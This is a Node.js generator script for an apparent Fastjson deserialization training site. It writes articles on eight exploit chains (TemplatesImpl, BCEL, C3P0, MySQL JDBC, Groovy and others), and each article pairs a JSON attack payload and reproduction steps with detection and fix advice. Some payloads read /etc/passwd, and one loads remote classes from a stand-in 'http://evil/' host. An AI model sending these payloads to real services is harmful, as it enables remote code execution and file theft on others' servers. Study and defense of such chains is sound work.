/**
 * 知识库全量内容生成器（Node.js，无第三方依赖）。
 * 运行：node content/generate.mjs
 * 生成：content/knowledge/<dir>/<id>.md 与同名 .chain.json
 */
import fs from 'fs';
import path from 'path';

const ROOT = path.resolve(process.cwd(), 'content/knowledge');

const chains = [
  {
    id: 'templatesimpl-rce', dir: '02-templates', title: 'TemplatesImpl 字节码执行', category: 'RCE链',
    difficulty: '进阶', affected: '<=1.2.24', dependencies: 'JDK 自带（需 SupportNonPublicField）',
    scenario: 'templatesimpl-rce', businessField: 'prefs', businessEndpoint: '/app/api/profile/save',
    summary: '通过 TemplatesImpl 的 _bytecodes 加载恶意字节码，在 newTransformer() 时执行静态代码块，实现不出网命令执行。',
    principle: [
      'TemplatesImpl 内部使用自定义 ClassLoader 定义 _bytecodes 中的字节码类；',
      '给私有字段 _bytecodes/_name/_tfactory 赋值需要开启 Feature.SupportNonPublicField；',
      '调用 newTransformer() 时实例化该类，触发 static 初始化块（命令执行）。'
    ],
    conditions: ['Fastjson <=1.2.24（低版本默认支持/易开启 SupportNonPublicField）', '攻击者可控 @type 与 _bytecodes', '目标 JDK 的 TemplatesImpl 可被反射赋值'],
    payload: '{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl",\n "_bytecodes":["<BASE64_BYTECODE>"],"_name":"a","_tfactory":{},"_outputProperties":{}}',
    detect: ['升级 Fastjson，禁用 SupportNonPublicField', '检测 _bytecodes 关键字', '限制 TemplatesImpl 加载'],
    steps: ['生成恶意字节码（class 的静态块执行命令）', '启用 SupportNonPublicField 发送 /api/templates', '验证：命令输出/beacon/文件产物'],
    chain: {
      entry: 'JSON.parseObject(text, Feature.SupportNonPublicField)',
      sink: 'TemplatesImpl.newTransformer -> 静态代码块执行',
      nodes: [
        { id: 'n1', layer: 0, type: 'entry', title: '入口 parseObject + SupportNonPublicField', className: 'com.alibaba.fastjson.JSON', method: 'parseObject', desc: '开启 SupportNonPublicField 后可给私有字段赋值，这是 TemplatesImpl 链的前提。', params: [{ name: 'text', value: 'HTTP 请求体', desc: '可控 JSON' }], code: 'Object o = JSON.parseObject(text, Feature.SupportNonPublicField);', next: ['n2'] },
        { id: 'n2', layer: 2, type: 'check', title: 'checkAutoType 加载 TemplatesImpl', className: 'com.alibaba.fastjson.parser.ParserConfig', method: 'checkAutoType', desc: '低版本默认允许加载 com.sun.org.apache.xalan...TemplatesImpl。', params: [{ name: 'typeName', value: 'TemplatesImpl 全限定名', desc: '由 @type 指定' }], code: 'Class<?> clazz = config.checkAutoType(typeName, null, features);', next: ['n3'] },
        { id: 'n3', layer: 3, type: 'gadget', title: '实例化并填充私有字段', className: 'com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl', method: 'setOutputProperties', desc: 'JavaBeanDeserializer 通过反射写入 _bytecodes/_name/_tfactory 等私有字段。', params: [{ name: '_bytecodes', value: 'base64 字节码数组', desc: '恶意类字节码' }, { name: '_tfactory', value: '{}', desc: '触发初始化的中转对象' }], code: 'Field f = clazz.getDeclaredField("_bytecodes");\nf.setAccessible(true);\nf.set(obj, bytecodes);', next: ['n4'] },
        { id: 'n4', layer: 4, type: 'trigger', title: '调用 newTransformer()', className: 'com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl', method: 'newTransformer', desc: 'Fastjson 在序列化/读取属性时触发 getter，进而调用 newTransformer。', params: [{ name: '_outputProperties', value: '{}', desc: '使 getter 被调用' }], code: 'public synchronized Transformer newTransformer() {\n    TransformerImpl t = new TransformerImpl(getTransletInstance(), ...);\n    return t;\n}', next: ['n5'] },
        { id: 'n5', layer: 5, type: 'sink', title: 'defineClass 执行静态块', className: 'com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl$TransletClassLoader', method: 'defineClass', desc: '自定义 ClassLoader 定义字节码并实例化，触发 static 块中的命令执行。', params: [], code: 'Class<?> c = defineClass(name, bytecodes, 0, bytecodes.length);\n// 实例化触发 static{}', next: [], versionNotes: { '<=1.2.24': '默认可用', '>=1.2.25': '需绕过 autoType 限制' } }
      ]
    }
  },
  {
    id: 'bcel-class-bypass', dir: '03-bcel', title: 'BCEL + Class 缓存绕过', category: 'AutoType', difficulty: '进阶',
    affected: '1.2.36~1.2.47', dependencies: 'tomcat-dbcp', scenario: 'bcel-class-bypass', businessField: 'prefs', businessEndpoint: '/app/api/profile/save',
    summary: '利用 java.lang.Class 缓存 org.apache.tomcat.dbcp.dbcp2.BasicDataSource，再用 BCEL ClassLoader 加载恶意字节码实现 RCE。',
    principle: ['java.lang.Class 先把 BasicDataSource 与 BCEL ClassLoader 写入 mappings 缓存，绕过黑名单', 'BasicDataSource 的 driverClassName 以 $$BCEL$$ 开头时，由 BCEL ClassLoader 解码并 defineClass', '实例化时加载驱动类，触发静态块'],
    conditions: ['Fastjson 1.2.36~1.2.47', '存在 tomcat-dbcp（BasicDataSource）', '可控 @type 与 driverClassName'],
    payload: '{"name":{"@type":"java.lang.Class","val":"org.apache.tomcat.dbcp.dbcp2.BasicDataSource"},"x":{"name":{"@type":"java.lang.Class","val":"com.sun.org.apache.bcel.internal.util.ClassLoader"},"y":{"@type":"...BasicDataSource","driverClassName":"$$BCEL$$..."}}}',
    detect: ['升级 Fastjson', '检测 $$BCEL$$ 特征', '移除不必要的 tomcat-dbcp 依赖'],
    steps: ['准备 BCEL 编码的恶意类', '发送缓存 + 触发组合包', '验证命令执行/beacon'],
    chain: {
      entry: 'JSON.parseObject', sink: 'BCEL ClassLoader.defineClass -> 执行',
      nodes: [
        { id: 'n1', layer: 0, type: 'entry', title: '入口 parseObject', className: 'com.alibaba.fastjson.JSON', method: 'parseObject', desc: '请求体可控，进入 Fastjson 解析。', params: [{ name: 'text', value: 'HTTP 请求体', desc: '可控' }], code: 'JSON.parseObject(text);', next: ['n2'] },
        { id: 'n2', layer: 2, type: 'check', title: 'Class 缓存绕过黑名单', className: 'java.lang.Class', method: 'forName', desc: '把 BasicDataSource/BCEL ClassLoader 写入 mappings，后续命中缓存跳过黑名单。', params: [{ name: 'val', value: '目标类名', desc: '缓存目标类' }], code: 'Class<?> c = Class.forName("org.apache.tomcat.dbcp.dbcp2.BasicDataSource");', next: ['n3'], versionNotes: { '1.2.36~1.2.47': '可用缓存绕过', '>=1.2.48': '缓存机制收紧' } },
        { id: 'n3', layer: 3, type: 'gadget', title: 'BasicDataSource driverClassName=$$BCEL$$', className: 'org.apache.tomcat.dbcp.dbcp2.BasicDataSource', method: 'setDriverClassName', desc: '设置 driverClassName 为 $$BCEL$$ 编码串。', params: [{ name: 'driverClassName', value: '$$BCEL$$...', desc: 'BCEL 编码的恶意类' }], code: 'public void setDriverClassName(String driverClassName) {\n    this.driverClassName = driverClassName;\n}', next: ['n4'] },
        { id: 'n4', layer: 5, type: 'sink', title: 'BCEL ClassLoader 解码并 defineClass', className: 'com.sun.org.apache.bcel.internal.util.ClassLoader', method: 'loadClass', desc: '识别 $$BCEL$$ 前缀，解码字节码并 defineClass，触发执行。', params: [], code: 'if (name.startsWith("$$BCEL$$")) {\n    byte[] b = decode(name);\n    return defineClass(null, b, 0, b.length);\n}', next: [] }
      ]
    }
  },
  {
    id: 'mybatis-bcel', dir: '03-bcel', title: 'MyBatis + BCEL (1.2.31~1.2.47)', category: 'AutoType', difficulty: '中级',
    affected: '1.2.31~1.2.47', dependencies: 'mybatis', scenario: 'mybatis-bcel', businessField: 'prefs', businessEndpoint: '/app/api/profile/save',
    summary: '先缓存 BCEL ClassLoader 与 UnpooledDataSource，再让 driver 使用 $$BCEL$$，触发加载执行。',
    principle: ['两步：先缓存类绕过黑名单，再触发 UnpooledDataSource.getConnection', 'driver 字符串由 BCEL ClassLoader 解码执行'],
    conditions: ['存在 mybatis', 'Fastjson 1.2.31~1.2.47'],
    payload: '[{"@type":"java.lang.Class","val":"com.sun.org.apache.bcel.internal.util.ClassLoader"},{"@type":"java.lang.Class","val":"org.apache.ibatis.datasource.unpooled.UnpooledDataSource"}]',
    detect: ['升级 Fastjson', '检测 $$BCEL$$', '限制 UnpooledDataSource'],
    steps: ['第一包缓存类', '第二包触发 getConnection', '验证'],
    chain: {
      entry: 'JSON.parse x2', sink: 'BCEL defineClass -> 执行',
      nodes: [
        { id: 'n1', layer: 0, type: 'entry', title: '两段请求进入 parse', className: 'com.alibaba.fastjson.JSON', method: 'parse', desc: '第一次缓存类，第二次触发。', params: [], code: 'JSON.parse(text1); JSON.parse(text2);', next: ['n2'] },
        { id: 'n2', layer: 2, type: 'check', title: '缓存 ClassLoader 与 DataSource', className: 'java.lang.Class', method: 'forName', desc: '把两个关键类写入 mappings。', params: [], code: 'Class.forName("org.apache.ibatis.datasource.unpooled.UnpooledDataSource");', next: ['n3'] },
        { id: 'n3', layer: 3, type: 'gadget', title: '设置 driver 为 $$BCEL$$', className: 'org.apache.ibatis.datasource.unpooled.UnpooledDataSource', method: 'setDriver', desc: 'driver 字符串交给 BCEL ClassLoader 解码。', params: [{ name: 'driver', value: '$$BCEL$$...', desc: '恶意类' }], code: 'dataSource.setDriver("$$BCEL$$...");', next: ['n4'] },
        { id: 'n4', layer: 5, type: 'sink', title: 'getConnection 触发加载', className: 'org.apache.ibatis.datasource.unpooled.UnpooledDataSource', method: 'getConnection', desc: '获取连接时加载 driver 类，执行静态块。', params: [], code: 'public Connection getConnection() { return doGetConnection(); }', next: [] }
      ]
    }
  },
  {
    id: 'c3p0-hex', dir: '04-c3p0', title: 'C3P0 二次反序列化（HexAsciiSerializedMap）', category: 'RCE链', difficulty: '高级',
    affected: '<=1.2.47', dependencies: 'c3p0 + commons-collections', scenario: 'c3p0-hex', businessField: 'prefs', businessEndpoint: '/app/api/profile/save',
    summary: '利用 WrapperConnectionPoolDataSource.userOverridesAsString 的 HexAsciiSerializedMap，触发二次反序列化（CC 链）。',
    principle: ['C3P0 解析 userOverridesAsString 时会反序列化 HexAsciiSerializedMap 内容', '借助 commons-collections gadget 在反序列化时执行命令'],
    conditions: ['存在 c3p0 与 commons-collections', '可控 userOverridesAsString'],
    payload: '{"a":{"@type":"java.lang.Class","val":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource"},"b":{"@type":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource","userOverridesAsString":"HexAsciiSerializedMap:..."}}',
    detect: ['升级 Fastjson', '检测 HexAsciiSerializedMap', '升级/移除 c3p0 旧版'],
    steps: ['生成 CC 链序列化数据并转 HexAscii 格式', '发送组合包', '验证'],
    chain: {
      entry: 'JSON.parseObject', sink: 'C3P0 反序列化 -> CC 链执行',
      nodes: [
        { id: 'n1', layer: 0, type: 'entry', title: '入口 parseObject', className: 'com.alibaba.fastjson.JSON', method: 'parseObject', desc: '请求体可控。', params: [], code: 'JSON.parseObject(text);', next: ['n2'] },
        { id: 'n2', layer: 2, type: 'check', title: '缓存 WrapperConnectionPoolDataSource', className: 'java.lang.Class', method: 'forName', desc: '缓存 C3P0 类绕过黑名单。', params: [], code: 'Class.forName("com.mchange.v2.c3p0.WrapperConnectionPoolDataSource");', next: ['n3'] },
        { id: 'n3', layer: 3, type: 'gadget', title: '设置 userOverridesAsString', className: 'com.mchange.v2.c3p0.WrapperConnectionPoolDataSource', method: 'setUserOverridesAsString', desc: '值以 HexAsciiSerializedMap: 开头，触发二次反序列化。', params: [{ name: 'userOverridesAsString', value: 'HexAsciiSerializedMap:...', desc: '序列化 payload' }], code: 'public void setUserOverridesAsString(String s) {\n    // 解析 HexAsciiSerializedMap 并反序列化\n}', next: ['n4'] },
        { id: 'n4', layer: 5, type: 'sink', title: 'commons-collections 反序列化执行', className: 'org.apache.commons.collections.functors.InvokerTransformer', method: 'transform', desc: 'CC 链在反序列化时调用 Runtime.exec。', params: [], code: 'InvokerTransformer t = new InvokerTransformer("exec", ...);', next: [] }
      ]
    }
  },
  {
    id: 'commons-io-rw', dir: '05-commons-io', title: 'Commons-IO 读写文件链', category: '文件读写', difficulty: '进阶',
    affected: '<=1.2.68', dependencies: 'commons-io', scenario: 'commons-io-rw', businessField: 'prefs', businessEndpoint: '/app/api/profile/save',
    summary: '利用 BOMInputStream/ReaderInputStream/URLReader 读取文件，或 WriterOutputStream/FileWriterWithEncoding 写文件。',
    principle: ['URLReader 读取 file:/// 或 http:// 资源', 'BOMInputStream 报错回显实现盲读', 'WriterOutputStream + FileWriterWithEncoding 写文件'],
    conditions: ['存在 commons-io（2.0~2.6 或 2.7~2.8）', '可控 @type 链'],
    payload: '{"x":{"@type":"org.apache.commons.io.input.BOMInputStream","delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"file:///etc/passwd"}}}}',
    detect: ['升级 commons-io/Fastjson', '检测 URLReader/BOMInputStream 特征', '限制 file 协议'],
    steps: ['读文件：构造 BOMInputStream + URLReader', '写文件：WriterOutputStream + FileWriterWithEncoding', '验证文件内容/marker'],
    chain: {
      entry: 'JSON.parseObject', sink: 'URLReader 读文件 / FileWriter 写文件',
      nodes: [
        { id: 'n1', layer: 0, type: 'entry', title: '入口 parseObject', className: 'com.alibaba.fastjson.JSON', method: 'parseObject', desc: '可控 JSON 触发 commons-io 对象构造。', params: [], code: 'JSON.parseObject(text);', next: ['n2'] },
        { id: 'n2', layer: 3, type: 'gadget', title: '构造 BOMInputStream/ReaderInputStream', className: 'org.apache.commons.io.input.BOMInputStream', method: '<init>', desc: '包装 URLReader，读取目标 URL/file。', params: [{ name: 'delegate', value: 'ReaderInputStream(URLReader)', desc: '读取源' }], code: 'URLReader r = new URLReader(new URL("file:///etc/passwd"));\nBOMInputStream b = new BOMInputStream(new ReaderInputStream(r));', next: ['n3'] },
        { id: 'n3', layer: 4, type: 'trigger', title: '读取/写出触发', className: 'org.apache.commons.io.input.ReaderInputStream', method: 'read', desc: '读取时触发 URLReader，错误信息可用于盲读。', params: [], code: 'int c = readerInputStream.read();', next: ['n4'] },
        { id: 'n4', layer: 5, type: 'sink', title: 'URLReader 访问文件/HTTP', className: 'jdk.nashorn.api.scripting.URLReader', method: '<init>', desc: '读取 file:/// 得到文件内容或发起 HTTP。', params: [{ name: 'url', value: 'file:///...', desc: '目标资源' }], code: 'public URLReader(URL url) { this.url = url; }', next: [] }
      ]
    }
  },
  {
    id: 'mysql-jdbc', dir: '06-mysql', title: 'MySQL JDBC 反序列化 RCE', category: 'RCE链', difficulty: '高级',
    affected: 'Fastjson 1.2.47~1.2.83（需 mysql 5.1.x）', dependencies: 'mysql-connector-java 5.1.11~5.1.48', scenario: 'mysql-jdbc', businessField: 'orderParams', businessEndpoint: '/app/api/order/query',
    summary: '通过 JDBC4Connection 的 statementInterceptors=ServerStatusDiffInterceptor 与 autoDeserialize=true，让 MySQL 服务端返回恶意序列化对象导致 RCE。',
    principle: ['客户端连接 fake MySQL 服务端', 'statementInterceptors 触发读取服务端返回的序列化数据', 'autoDeserialize=true 时反序列化任意对象（CC 链）'],
    conditions: ['目标 classpath 有 mysql-connector-java 5.1.x', '可控连接参数', '存在 fake MySQL 服务端提供恶意数据'],
    payload: '{"@type":"com.mysql.jdbc.JDBC4Connection","hostToConnectTo":"127.0.0.1","portToConnectTo":3306,"info":{"user":"x","password":"x","statementInterceptors":"com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor","autoDeserialize":"true"},"databaseToConnectTo":"db","url":""}',
    detect: ['升级 mysql-connector', '关闭 autoDeserialize', '限制 JDBC 连接参数可控'],
    steps: ['启动 fake MySQL 服务端并提供 CC 序列化数据', '发送 JDBC4Connection payload', '验证连接日志与命令执行'],
    chain: {
      entry: 'JSON.parseObject', sink: 'MySQL 客户端反序列化服务端数据 -> CC 链',
      nodes: [
        { id: 'n1', layer: 0, type: 'entry', title: '入口 parseObject', className: 'com.alibaba.fastjson.JSON', method: 'parseObject', desc: '可控 JSON 指定 JDBC 连接参数。', params: [], code: 'JSON.parseObject(text);', next: ['n2'] },
        { id: 'n2', layer: 3, type: 'gadget', title: '实例化 JDBC4Connection', className: 'com.mysql.jdbc.JDBC4Connection', method: 'connect', desc: '连接 fake MySQL 服务端。', params: [{ name: 'hostToConnectTo', value: '127.0.0.1', desc: 'fake server' }, { name: 'statementInterceptors', value: 'ServerStatusDiffInterceptor', desc: '拦截器触发读取' }], code: 'JDBC4Connection c = new JDBC4Connection(...);', next: ['n3'] },
        { id: 'n3', layer: 4, type: 'trigger', title: '读取服务端序列化数据', className: 'com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor', method: 'preProcess', desc: '服务端返回 ResultSet / 自定义数据时进入读取。', params: [{ name: 'autoDeserialize', value: 'true', desc: '允许反序列化' }], code: '// ServerStatusDiffInterceptor 触发结果集读取', next: ['n4'] },
        { id: 'n4', layer: 5, type: 'sink', title: '反序列化 CC gadget', className: 'com.mysql.jdbc.ResultSetImpl', method: 'getObject', desc: '读取自动反序列化，触发 CC 链执行。', params: [], code: 'readObject(...) -> InvokerTransformer -> Runtime.exec', next: [] }
      ]
    }
  },
  {
    id: 'groovy-rce', dir: '07-groovy', title: 'Groovy 类加载 RCE', category: 'RCE链', difficulty: '高级',
    affected: '1.2.76~1.2.83', dependencies: 'groovy', scenario: 'groovy-rce', businessField: 'prefs', businessEndpoint: '/app/api/profile/save',
    summary: '缓存 CompilationFailedException，配置 classpathList 指向远程 HTTP，加载恶意 Groovy ASTTransformation 执行命令。',
    principle: ['先缓存异常类绕过限制', 'JavaStubCompilationUnit/CompilerConfiguration.classpathList 指向远程类', '编译阶段加载 ASTTransformation 静态块执行'],
    conditions: ['存在 groovy 依赖', '可控 classpathList', '可访问恶意 HTTP 类'],
    payload: '{"@type":"org.codehaus.groovy.control.ProcessingUnit","@type":"org.codehaus.groovy.tools.javac.JavaStubCompilationUnit","config":{"@type":"org.codehaus.groovy.control.CompilerConfiguration","classpathList":"http://evil/"}}',
    detect: ['升级 Fastjson', '检测 classpathList 远程地址', '限制 groovy 编译外部类'],
    steps: ['缓存异常类', '设置 classpath 远程类', '触发编译加载执行'],
    chain: {
      entry: 'JSON.parse JSON.parse', sink: 'Groovy 编译加载远程类执行',
      nodes: [
        { id: 'n1', layer: 0, type: 'entry', title: '入口 parse', className: 'com.alibaba.fastjson.JSON', method: 'parse', desc: '两段请求：先缓存，再触发。', params: [], code: 'JSON.parse(text1); JSON.parse(text2);', next: ['n2'] },
        { id: 'n2', layer: 2, type: 'check', title: '缓存 CompilationFailedException', className: 'java.lang.Exception', method: '<init>', desc: '缓存异常类以便后续引用。', params: [], code: 'new org.codehaus.groovy.control.CompilationFailedException(...);', next: ['n3'] },
        { id: 'n3', layer: 3, type: 'gadget', title: '配置 classpathList 远程类', className: 'org.codehaus.groovy.control.CompilerConfiguration', method: 'setClasspathList', desc: '让 Groovy 从远程 HTTP 加载类。', params: [{ name: 'classpathList', value: 'http://evil/', desc: '恶意类地址' }], code: 'config.setClasspathList("http://evil/");', next: ['n4'] },
        { id: 'n4', layer: 5, type: 'sink', title: 'ASTTransformation 静态块执行', className: 'org.codehaus.groovy.transform.ASTTransformation', method: 'visit', desc: '编译时加载并执行恶意 Transformation。', params: [], code: '// 加载 META-INF/services 中的 ASTTransformation -> static{}', next: [] }
      ]
    }
  },
  {
    id: 'aspectj-readfile', dir: '08-aspectj', title: 'AspectJ 报错回显读文件', category: '文件读取', difficulty: '中级',
    affected: '1.2.68~1.2.80', dependencies: 'aspectjtools', scenario: 'aspectj-readfile', businessField: 'orderParams', businessEndpoint: '/app/api/order/query',
    summary: '利用 BasicCompilationUnit 的 fileName 指向目标文件，通过编译报错回显文件内容。',
    principle: ['SourceTypeCollisionException 提供编译单元上下文', 'BasicCompilationUnit(fileName) 读取文件', 'java.lang.Character 转换时抛错带回显'],
    conditions: ['存在 aspectjtools', '可控 fileName 与类构造'],
    payload: '{"@type":"java.lang.Character","c":{"@type":"org.aspectj.org.eclipse.jdt.internal.core.BasicCompilationUnit","fileName":"/etc/passwd"}}',
    detect: ['升级 Fastjson', '检测 BasicCompilationUnit/fileName', '限制报错回显'],
    steps: ['缓存异常类', '构造 BasicCompilationUnit 指向文件', '触发 Character 转换报错读内容'],
    chain: {
      entry: 'JSON.parse', sink: 'BasicCompilationUnit 读取文件 -> 报错回显',
      nodes: [
        { id: 'n1', layer: 0, type: 'entry', title: '入口 parse', className: 'com.alibaba.fastjson.JSON', method: 'parse', desc: '可控 JSON。', params: [], code: 'JSON.parse(text);', next: ['n2'] },
        { id: 'n2', layer: 3, type: 'gadget', title: '构造 BasicCompilationUnit', className: 'org.aspectj.org.eclipse.jdt.internal.core.BasicCompilationUnit', method: '<init>', desc: 'fileName 指向目标文件。', params: [{ name: 'fileName', value: '/etc/passwd', desc: '要读取的文件' }], code: 'new BasicCompilationUnit(fileName.toCharArray(), null, fileName, null);', next: ['n3'] },
        { id: 'n3', layer: 4, type: 'trigger', title: 'Character 赋值触发转换', className: 'java.lang.Character', method: 'valueOf', desc: '将对象转 char 时抛异常，回显文件内容。', params: [], code: 'Character c = (Character) obj;', next: ['n4'] },
        { id: 'n4', layer: 5, type: 'sink', title: '读取文件内容并回显', className: 'org.aspectj.org.eclipse.jdt.internal.core.BasicCompilationUnit', method: 'getContents', desc: '报错信息中包含文件内容。', params: [], code: 'char[] contents = getContents();', next: [] }
      ]
    }
  }
];

function frontMatter(c) {
  return `---\nid: ${c.id}\ntitle: ${c.title}\ncategory: ${c.category}\nnavLabel: ${c.navLabel || ''}\nnavOrder: ${c.navOrder || 999}\nlearnOrder: ${c.learnOrder || 999}\ndifficulty: ${c.difficulty}\naffected: ${JSON.stringify(c.affected)}\ndependencies: ${c.dependencies || ''}\nscenario: ${c.scenario}\nbusinessEndpoint: ${c.businessEndpoint || ''}\nbusinessField: ${c.businessField || ''}\nsummary: ${c.summary}\n---\n`;
}

function article(c) {
  const principles = c.principle.map(x => '- ' + x).join('\n');
  const conditions = c.conditions.map(x => '- ' + x).join('\n');
  const detect = c.detect.map(x => '- ' + x).join('\n');
  const steps = c.steps.map((x, i) => `${i + 1}. ${x}`).join('\n');
  return `${frontMatter(c)}
# ${c.title}

## 概览
${c.summary}

> 适用版本：${c.affected}　依赖：${c.dependencies || '无'}

## 原理
${principles}

## 调用链
点击右上「🔗 查看调用链」逐层展开：入口 → 解析/校验 → gadget → sink。

## 触发条件
${conditions}

## 复现步骤
${steps}

## Payload
\`\`\`json
${c.payload}
\`\`\`

## 检测与修复
${detect}

## 业务场景绑定
- 业务端点：\`${c.businessEndpoint || '-'}\`
- 注入字段：\`${c.businessField || '-'}\`
- 在右侧「业务场景 → 个人中心/订单查询」中编辑该字段即可复现。
`;
}

const NAV = {
  'templatesimpl-rce': ['TemplatesImpl RCE', 7, 10],
  'jndi-class-bypass': ['JNDI+Class绕过', 8, 11],
  'bcel-class-bypass': ['BCEL+Class绕过', 9, 12],
  'mybatis-bcel': ['Mybatis+BCEL', 10, 13],
  'c3p0-hex': ['C3P0二次反序列化', 11, 14],
  'commons-io-rw': ['读文件(报错)', 16, 30],
  'mysql-jdbc': ['MySQL JDBC RCE', 22, 36],
  'groovy-rce': ['Groovy RCE', 23, 40],
  'aspectj-readfile': ['Aspectj 读文件', 25, 42],
  'autotype-basics': ['AutoType 基础', 90, 1],
  'detection-defense': ['检测与防御总览', -2, -2],
  'version-matrix': ['版本与利用链矩阵', -1, -1]
};
for (const c of chains) {
  if (NAV[c.id]) { c.navLabel = NAV[c.id][0]; c.navOrder = NAV[c.id][1]; c.learnOrder = NAV[c.id][2]; }
  const dir = path.join(ROOT, c.dir);
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, c.id + '.md'), article(c), 'utf8');
  fs.writeFileSync(path.join(dir, c.id + '.chain.json'), JSON.stringify(c.chain, null, 2), 'utf8');
  console.log('generated', c.id);
}

// 额外：检测与防御、版本矩阵（无链）
const extra = [
  {
    id: 'detection-defense', dir: '09-defense', title: 'Fastjson 检测与防御总览', category: '防御', difficulty: '入门', affected: 'all', dependencies: '', scenario: '', businessEndpoint: '', businessField: '', summary: '汇总 Fastjson 漏洞的检测特征、修复建议与版本升级策略。',
    body: `## 检测特征
- 请求体出现 @type 字段及可疑类名（TemplatesImpl、JdbcRowSetImpl、BasicDataSource、WrapperConnectionPoolDataSource 等）
- 出现 $$BCEL$$、HexAsciiSerializedMap、_bytecodes、statementInterceptors、autoDeserialize 等关键字
- DNS/JNDI/LDAP/RMI 外连异常

## 修复建议
- 升级到安全版本，开启 safeMode
- 配置 autoType 白名单，禁止不必要依赖
- 对 JSON 输入做严格校验
- 限制服务器出网与 JDBC 参数可控

## 业务影响
- 反序列化 RCE 通常直接导致服务器失陷，需结合 WAF、RASP、日志审计多层防护。`
  },
  {
    id: 'version-matrix', dir: '00-basic', title: 'Fastjson 版本与利用链矩阵', category: '基础', difficulty: '入门', affected: 'all', dependencies: '', scenario: '', businessEndpoint: '', businessField: '', summary: '按版本梳理主要利用链的适用性，便于选择练习环境。',
    body: `## 版本矩阵（教学用）
| 版本 | 典型链 |
|---|---|
| <=1.2.24 | TemplatesImpl、autoType 基础 |
| 1.2.25~1.2.47 | JNDI + Class 缓存、BCEL、MyBatis-BCEL、C3P0 |
| 1.2.48~1.2.68 | Commons-IO 读写、部分 JNDI |
| 1.2.68~1.2.80 | AspectJ 读文件、Commons-IO 变体 |
| 1.2.76~1.2.83 | Groovy 类加载 |
| 依赖 mysql 5.1.x | MySQL JDBC 反序列化 |

> 版本矩阵需随实测更新；不同依赖组合会影响可用性。`
  }
];
for (const c of extra) {
  if (NAV[c.id]) { c.navLabel = NAV[c.id][0]; c.navOrder = NAV[c.id][1]; c.learnOrder = NAV[c.id][2]; }
  const dir = path.join(ROOT, c.dir);
  fs.mkdirSync(dir, { recursive: true });
  const md = `${frontMatter(c)}\n# ${c.title}\n\n${c.body}\n`;
  fs.writeFileSync(path.join(dir, c.id + '.md'), md, 'utf8');
  console.log('generated', c.id);
}
console.log('done');
